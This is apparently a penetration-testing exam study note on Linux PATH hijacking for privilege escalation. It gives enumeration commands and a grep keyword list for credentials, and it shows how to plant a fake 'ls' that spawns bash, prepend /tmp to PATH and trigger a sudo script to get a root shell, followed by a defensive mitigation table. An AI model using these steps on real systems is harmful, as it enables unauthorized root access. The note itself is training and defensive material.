```markdown
---
tags:
  - cpts
  - penetration-testing
  - path-abuse
date: "2023-10-05"
status: complete
difficulty: intermediate
---

# PATH Abuse

> **🎯 Objective:** Understand and exploit PATH variable manipulation for privilege escalation.

---

## 📋 Overview

PATH environment variable manipulation to achieve privilege escalation by hijacking command execution through directory precedence and writable path exploitation.

**Key Concepts:**
- PATH Variable Basics
- PATH Hijacking Attack Vectors
- Common Attack Scenarios
- Enumeration Techniques
- Exploitation Examples
- Detection & Enumeration
- Defensive Considerations

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Check current PATH
echo $PATH
env | grep PATH

# Typical PATH structure
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games
```

### Service-Specific Enumeration
```bash
# Current user PATH
echo $PATH

# Other users' PATH (from environment)
cat /home/*/.bashrc | grep PATH
cat /home/*/.profile | grep PATH

# System-wide PATH settings
cat /etc/environment
cat /etc/profile
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `sudo -l` output | Lists scripts with potential relative commands |
| `/etc/crontab`, `/etc/cron.d/*` | Cron jobs executing scripts with relative paths |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Current directory (.) in PATH | High | Critical |
| Writable directories in PATH | Medium | High |
| Scripts using relative commands | Low | Medium |

### Misconfiguration Checklist
- [ ] Current directory (.) in PATH
- [ ] Writable directories in PATH
- [ ] Scripts using relative commands

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Current Directory Injection
```bash
# Add current directory to PATH (dangerous!)
PATH=.:$PATH
export PATH

# Create malicious script
echo 'echo "PATH HIJACKED!"' > ls
chmod +x ls

# Execute - runs our script instead of /bin/ls
ls
```

### Attack Vector 2: Writable Directory Exploitation
```bash
# Find writable directories in PATH
echo $PATH | tr ':' '\n' | xargs ls -ld 2>/dev/null | grep "^d.w"

# Check for writable dirs
for dir in $(echo $PATH | tr ':' '\n'); do
    if [ -w "$dir" ]; then
        echo "Writable: $dir"
    fi
done
```

### Attack Vector 3: Sudo Script with Relative Commands
```bash
# Create malicious binaries
echo '#!/bin/bash' > /tmp/ls
echo '/bin/bash' >> /tmp/ls
chmod +x /tmp/ls

# Modify PATH to prioritize /tmp
export PATH=/tmp:$PATH

# Execute vulnerable sudo script
sudo /home/user/script.sh  # Triggers our malicious 'ls'
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Verify SUID bash
ls -la /bin/bash
/bin/bash -p  # Gain root shell
```

### Persistence & Lateral Movement
N/A

---

## 🗺️ Exam Mental Model

```text
PATH Abuse -> PATH Variable Basics -> PATH Hijacking Attack Vectors -> Common Attack Scenarios -> Enumeration Techniques -> Exploitation Examples -> Detection & Enumeration -> Defensive Considerations
```

> [!SUCCESS] PATH Abuse Rule of Thumb
> Always prioritize writable directories in PATH and check for scripts using relative commands.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Current directory injection | Monitor PATH variable changes | Remove current directory from PATH |
| Writable directory exploitation | Regularly audit writable directories in PATH | Restrict write permissions on critical directories |
| Sudo script with relative commands | Review sudo configurations and scripts | Use absolute paths in scripts |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Manipulating the PATH variable can lead to privilege escalation.
> 2. Writable directories in PATH are high-risk targets for exploitation.
> 3. Scripts using relative commands are vulnerable to hijacking.

---

## 🔗 Related Topics

- [[PATH Variable Manipulation]]
- [[Privilege Escalation Techniques]]
- [[Cronjob Exploitation]]

---

## 🧪 Practice

- [ ] HTB Room: PATH Abuser
- [ ] CTF Challenge: Path Traversal
- [ ] Reproduce exploit manually without tools
```